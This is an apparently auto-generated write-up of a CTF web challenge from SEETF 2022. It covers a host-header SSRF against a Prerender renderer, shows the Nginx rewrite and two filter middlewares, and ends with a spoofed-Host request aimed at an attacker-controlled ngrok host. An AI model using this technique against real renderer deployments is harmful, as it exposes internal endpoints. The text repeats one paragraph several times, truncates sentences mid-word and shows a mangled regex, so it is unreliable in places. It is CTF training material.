# Star Cereal Episode 3: The Revenge of the Breakfast - Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F8F734064167CAFA`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: web/star-cereal-3/solve/solve.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/star-cereal-3/solve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

This challenge was heavily inspired by Favorite Emojis - ACSC 2021. The challenge was centred around the unsafe use of dynamic renderers such as Prerender, which are pretty much SSRF-as-a-service. The main idea is that we could trick the dynamic renderer to render a sensitive internal endpoint by using a custom host header, since the Nginx configuration rewrites the URL using the host header as follows: When I attempted this challenge, many participants used client-side redirects to get the renderer to display the flag in the response body. This time, I added some extra checks to force the players to obtain XSS within the Chromium renderer and make use of the localhost:3000 origin to bypass

## Concept

This challenge was heavily inspired by Favorite Emojis - ACSC 2021. The challenge was centred around the unsafe use of dynamic renderers such as Prerender, which are pretty much SSRF-as-a-service. The main idea is that we could trick the dynamic renderer to render a sensitive internal endpoint by using a custom host header, since the Nginx configuration rewrites the URL using the host header as follows: When I attempted this challenge, many participants used client-side redirects to get the renderer to display the flag in the response body. This time, I added some extra checks to force the players to obtain XSS within the Chromium renderer and make use of the localhost:3000 origin to bypass

## Objective

Reproduce the documented solution for Star Cereal Episode 3: The Revenge of the Breakfast - Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Main Ideas
- Main Ideas (command 2)
- Main Ideas (command 3)
- Solution

## Phases

### analysis: Main Ideas

This challenge was heavily inspired by Favorite Emojis - ACSC 2021. The challenge was centred around the unsafe use of dynamic renderers such as Prerender, which are pretty much SSRF-as-a-service. The main idea is that we could trick the dynamic renderer to render a sensitive internal endpoint by using a custom host header, since the Nginx configuration rewrites the URL using the host header as follows: When I attempted this challenge, many participants used client-side redirects to get the rend

Documented artifact:
if ($prerender = 1) {
    rewrite .* /$scheme://$host$request_uri? break;
    proxy_pass http://prerender:3000;
}

### analysis: Main Ideas (command 2)

This challenge was heavily inspired by Favorite Emojis - ACSC 2021. The challenge was centred around the unsafe use of dynamic renderers such as Prerender, which are pretty much SSRF-as-a-service. The main idea is that we could trick the dynamic renderer to render a sensitive internal endpoint by using a custom host header, since the Nginx configuration rewrites the URL using the host header as follows: When I attempted this challenge, many participants used client-side redirects to get the rend

```javascript
const validateUrls = (req, res, next) => {

    let matches = url.parse(req.prerender.url).href.match(/^(http:\/\/|https:\/\/)app/gi)
    if (!matches) {
        return res.send(403, 'NO_FLAG_FOR_YOU_MUAHAHAHA');
    }
    
    next();
}
```

### analysis: Main Ideas (command 3)

This challenge was heavily inspired by Favorite Emojis - ACSC 2021. The challenge was centred around the unsafe use of dynamic renderers such as Prerender, which are pretty much SSRF-as-a-service. The main idea is that we could trick the dynamic renderer to render a sensitive internal endpoint by using a custom host header, since the Nginx configuration rewrites the URL using the host header as follows: When I attempted this challenge, many participants used client-side redirects to get the rend

```javascript
const noScriptsPlease = (req, res, next) => {
    
    if (!req.prerender.content || req.prerender.renderType != 'html') {
        return next();
    }

    var matches = req.prerender.content.toString().match(/(?:[\S\s]*?)/gi);
    if (matches)
        return res.send(403, 'NO_FLAG_FOR_YOU_MUAHAHAHA');

    matches = req.prerender.content.toString().match(/]+?rel="import"[^>]*?>/i);
    if (matches)
        return res.send(403, 'NO_FLAG_FOR_YOU_MUAHAHAHA');

    next();
}
```

### exploitation: Solution

Host the outer.html and inner.html files, then make a request to outer.html:

Documented artifact:
GET /outer.html HTTP/1.1
Host: app@7022-42-60-216-15.ngrok.io
User-Agent: googlebot

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `web/star-cereal-3/solve/solve.md`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/star-cereal-3/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
